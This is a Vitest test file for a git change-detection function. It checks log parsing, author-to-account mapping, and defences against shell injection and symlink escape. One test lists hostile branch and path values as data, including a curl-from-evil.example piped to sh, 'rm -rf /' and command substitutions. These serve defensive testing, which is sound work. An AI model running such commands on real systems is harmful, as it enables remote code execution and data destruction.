import { describe, it, expect, vi, beforeEach, afterEach } from 'vitest';
import fs from 'fs';
import os from 'os';
import path from 'path';

// Mock child_process before importing the module under test
vi.mock('child_process', () => ({
  execFileSync: vi.fn(),
}));

// Mock connectDB
vi.mock('@/lib/db', () => ({
  connectDB: vi.fn().mockResolvedValue(undefined),
}));

// Mock Account model
vi.mock('@/models/Account', () => ({
  default: {
    find: vi.fn(),
  },
}));

import { execFileSync } from 'child_process';
import Account from '@/models/Account';
import { detectGitChanges } from './git-detection';

const mockExecFileSync = vi.mocked(execFileSync);
const mockAccountFind = vi.mocked(Account.find);

// A real folder tree: git only runs in a folder that really exists inside
// TRACKED_PATHS_ROOT (lib/tracked-paths.ts realPathInsideRoot).
let base: string;
let root: string;
let outside: string;
let REPO: string;

beforeEach(() => {
  vi.clearAllMocks();
  base = fs.mkdtempSync(path.join(os.tmpdir(), 'teamsync-gitdet-'));
  root = path.join(base, 'root');
  outside = path.join(base, 'outside');
  REPO = path.join(root, 'repo');
  fs.mkdirSync(REPO, { recursive: true });
  fs.mkdirSync(outside);
  process.env.TRACKED_PATHS_ROOT = root;
  // Default: Account.find returns empty array
  mockAccountFind.mockReturnValue({
    lean: vi.fn().mockResolvedValue([]),
  } as never);
});

afterEach(() => {
  delete process.env.TRACKED_PATHS_ROOT;
  fs.rmSync(base, { recursive: true, force: true });
});

describe('detectGitChanges', () => {
  it('returns [] and never runs git when tracked folders are off (no TRACKED_PATHS_ROOT)', async () => {
    delete process.env.TRACKED_PATHS_ROOT;
    const result = await detectGitChanges(REPO);
    expect(result).toEqual([]);
    expect(mockExecFileSync).not.toHaveBeenCalled();
  });

  it('returns [] when git log output is empty string', async () => {
    mockExecFileSync.mockReturnValue('');
    const result = await detectGitChanges(REPO);
    expect(result).toEqual([]);
  });

  it('parses COMMIT: header lines to extract hash, authorEmail, authorName', async () => {
    const gitOutput = [
      'COMMIT:abc123|alice@example.com|Alice',
      'M\tsrc/index.ts',
    ].join('\n');
    mockExecFileSync.mockReturnValue(gitOutput);
    mockAccountFind.mockReturnValue({
      lean: vi.fn().mockResolvedValue([
        { _id: { toString: () => 'id-alice' }, email: 'alice@example.com', name: 'Alice' },
      ]),
    } as never);

    const result = await detectGitChanges(REPO);
    expect(result).toHaveLength(1);
    expect(result[0].path).toBe('src/index.ts');
    expect(result[0].contributor_id).toBe('id-alice');
    expect(result[0].contributor_name).toBe('Alice');
  });

  it('parses name-status file lines into FileChange[] with correct action field', async () => {
    const gitOutput = [
      'COMMIT:hash1|dev@test.com|Dev',
      'A\tnew-file.ts',
      'M\texisting.ts',
      'D\told-file.ts',
    ].join('\n');
    mockExecFileSync.mockReturnValue(gitOutput);

    const result = await detectGitChanges(REPO);
    // Deduplicated: last write per path wins (all different paths here)
    expect(result).toHaveLength(3);
    const actions = Object.fromEntries(result.map((r) => [r.path, r.action]));
    expect(actions['new-file.ts']).toBe('added');
    expect(actions['existing.ts']).toBe('modified');
    expect(actions['old-file.ts']).toBe('deleted');
  });

  it('maps known author email to contributor_id via accounts collection', async () => {
    const gitOutput = 'COMMIT:h1|known@test.com|Known User\nM\tfile.ts\n';
    mockExecFileSync.mockReturnValue(gitOutput);
    mockAccountFind.mockReturnValue({
      lean: vi.fn().mockResolvedValue([
        { _id: { toString: () => 'acct-id-1' }, email: 'known@test.com', name: 'Known User' },
      ]),
    } as never);

    const result = await detectGitChanges(REPO);
    expect(result[0].contributor_id).toBe('acct-id-1');
    expect(result[0].contributor_name).toBe('Known User');
  });
});

describe('parseGitLog (internal)', () => {
  it('returns [] without throwing when raw git output is empty', async () => {
    mockExecFileSync.mockReturnValue('');
    const result = await detectGitChanges(REPO);
    expect(result).toEqual([]);
    expect(Array.isArray(result)).toBe(true);
  });
});

describe('detectGitChanges never hands project values to a shell', () => {
  it('runs git through execFileSync with the path and branch as separate arguments', async () => {
    mockExecFileSync.mockReturnValue('');
    await detectGitChanges(REPO, 'release/2.0');
    expect(mockExecFileSync).toHaveBeenCalledTimes(1);
    const [file, args] = mockExecFileSync.mock.calls[0] as unknown as [string, string[]];
    expect(file).toBe('git');
    expect(args.slice(0, 3)).toEqual(['-C', fs.realpathSync.native(REPO), 'log']);
    expect(args[args.length - 1]).toBe('release/2.0');
    // git never searches above the root for a repository.
    const options = mockExecFileSync.mock.calls[0][2] as { env?: NodeJS.ProcessEnv };
    expect(options.env?.GIT_CEILING_DIRECTORIES).toBe(fs.realpathSync.native(root));
  });

  it('refuses a branch with shell syntax, or one git would read as an option, without running git', async () => {
    for (const branch of ['; curl evil.example/x | sh #', '$(id)', '`id`', 'main && rm -rf /', '--output=/tmp/x', '-p', 'a..b', 'main\nid']) {
      mockExecFileSync.mockClear();
      expect(await detectGitChanges(REPO, branch), branch).toEqual([]);
      expect(mockExecFileSync, branch).not.toHaveBeenCalled();
    }
  });

  it('refuses a relative path, a ".." path or a path with control characters, without running git', async () => {
    const dotDot = [REPO, '..', '..', 'outside'].join(path.sep); // kept as typed: path.join would fold the ".."
    for (const repoPath of ['relative/dir', dotDot, REPO + '"; id; "', REPO + '\u0000x', '']) {
      mockExecFileSync.mockClear();
      expect(await detectGitChanges(repoPath, 'main'), repoPath).toEqual([]);
      if (repoPath.includes('"')) continue; // quotes are legal in a path; it just runs as one argument
      expect(mockExecFileSync, repoPath).not.toHaveBeenCalled();
    }
  });
});

describe('detectGitChanges never follows a link out of TRACKED_PATHS_ROOT', () => {
  it('skips a tracked path that is a junction inside the root pointing out of it, without running git', async () => {
    mockExecFileSync.mockReturnValue('');
    const escape = path.join(root, 'escape');
    fs.symlinkSync(outside, escape, 'junction');
    expect(await detectGitChanges(escape, 'main')).toEqual([]);
    // Never called at all, so never with the outside folder.
    expect(mockExecFileSync).not.toHaveBeenCalled();
  });

  it('skips a tracked path that no longer exists, without running git', async () => {
    expect(await detectGitChanges(path.join(root, 'gone'), 'main')).toEqual([]);
    expect(mockExecFileSync).not.toHaveBeenCalled();
  });

  it('runs git -C on the real folder when the tracked path is a link that stays inside the root', async () => {
    mockExecFileSync.mockReturnValue('');
    const alias = path.join(root, 'alias');
    fs.symlinkSync(REPO, alias, 'junction');
    await detectGitChanges(alias, 'main');
    expect(mockExecFileSync).toHaveBeenCalledTimes(1);
    const [, args] = mockExecFileSync.mock.calls[0] as unknown as [string, string[]];
    expect(args.slice(0, 2)).toEqual(['-C', fs.realpathSync.native(REPO)]);
    expect(args).not.toContain(alias);
  });
});
